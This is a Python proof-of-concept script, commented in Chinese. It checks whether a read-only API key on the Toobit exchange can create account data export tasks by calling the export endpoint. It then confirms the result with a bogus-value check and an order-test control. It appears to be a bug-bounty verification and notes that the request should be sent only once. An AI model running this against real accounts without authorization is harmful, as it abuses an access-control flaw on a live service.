#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
Toobit 开放 API —— 只读 API Key 越权创建账户数据导出任务
入口: POST https://api.toobit.com/api/v1/account/download/apply
口径: v1 签名（业务参数在 query，timestamp 最后，signature=HMAC-SHA256(query_string)）
用法:
  export TOOBIT_KEY=... TOOBIT_SECRET=...
  python toobit_api_readonly_download_apply.py
  python toobit_api_readonly_download_apply.py --apply-only
注意: 每次 apply 消耗账号每月导出配额（权重 1000），只发 1 次。
"""
import os, sys, time, hmac, hashlib, json, urllib.request, urllib.parse

HOST = "https://api.toobit.com"
KEY = os.environ.get("TOOBIT_KEY", "")
SECRET = os.environ.get("TOOBIT_SECRET", "").encode()


def sign(qs: str) -> str:
    return hmac.new(SECRET, qs.encode(), hashlib.sha256).hexdigest()


def build(path: str, params: dict):
    """params 按顺序拼，timestamp 恒排最后，signature 追加在末尾。"""
    ts = str(int(time.time() * 1000))
    items = [(k, str(v)) for k, v in params.items()] + [("timestamp", ts)]
    qs = urllib.parse.urlencode(items)
    sig = sign(qs)
    return f"{path}?{qs}&signature={sig}"


def call(method: str, path: str, params=None):
    url = build(path, params or {})
    req = urllib.request.Request(HOST + url, method=method)
    req.add_header("X-BB-APIKEY", KEY)
    req.add_header("User-Agent", "curl/8.5.0")
    try:
        with urllib.request.urlopen(req, timeout=20) as r:
            return r.status, r.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")


def main():
    if not KEY or not SECRET:
        sys.exit("need TOOBIT_KEY / TOOBIT_SECRET")

    # ---- 1) 权限基线：必须读到 READ_ONLY ----
    st, body = call("GET", "/api/v2/user/query-api", {"recvWindow": 5000})
    print(f"[baseline] GET /api/v2/user/query-api -> {st}\n{body}\n")
    if st != 200:
        print("[!] 基线不过：Key/IP/签名有问题，先修这里再继续")
        return
    perms = (json.loads(body).get("data") or {}).get("permissions") or {}
    modes = {k: (v or {}).get("accessMode") for k, v in perms.items() if isinstance(v, dict)}
    print(f"[baseline] accessMode = {modes}")

    # ---- 2) 命中点：只读 Key 创建导出任务 ----
    st, body = call("POST", "/api/v1/account/download/apply", {"downloadType": "ORDER"})
    print(f"[hit] POST /api/v1/account/download/apply?downloadType=ORDER -> {st}\n{body}\n")
    hit = st == 200 and '"id"' in body and "INIT" in body
    print(f"[+] 只读 Key 创建导出任务: {'成立' if hit else '未成立'}（记录 id 见上，仅此一次，勿重刷）")

    if "--apply-only" in sys.argv:
        return

    # ---- 3) 分叉：非法值应得业务错误码 ----
    st, body = call("POST", "/api/v1/account/download/apply", {"downloadType": "BOGUS"})
    print(f"[split] downloadType=BOGUS -> {st} {body}")
    print("[+] -1130 = 服务端真实解析参数，非统一拦截层" if "-1130" in body else "[?] 未见 -1130，注意甄别")

    # ---- 4) 正对照：同 Key 打真实写端点必须 -1020 ----
    st, body = call("POST", "/api/v1/spot/orderTest",
                    {"symbol": "BTCUSDT", "side": "BUY", "type": "LIMIT",
                     "quantity": "0.00001", "price": "1"})
    print(f"[ctrl] POST /api/v1/spot/orderTest -> {st} {body}")
    print("[+] 正对照确认权限位机制在生效（-1020）—— 因此上面 apply 的 200 属漏挂" if "-1020" in body else "[?] 正对照非 -1020，谨慎下结论")

    # ---- 5) 读面复核：无落单 ----
    st, body = call("GET", "/api/v1/futures/openOrders", {"recvWindow": 5000})
    print(f"[read] GET /api/v1/futures/openOrders -> {st} {body}")


if __name__ == "__main__":
    main()
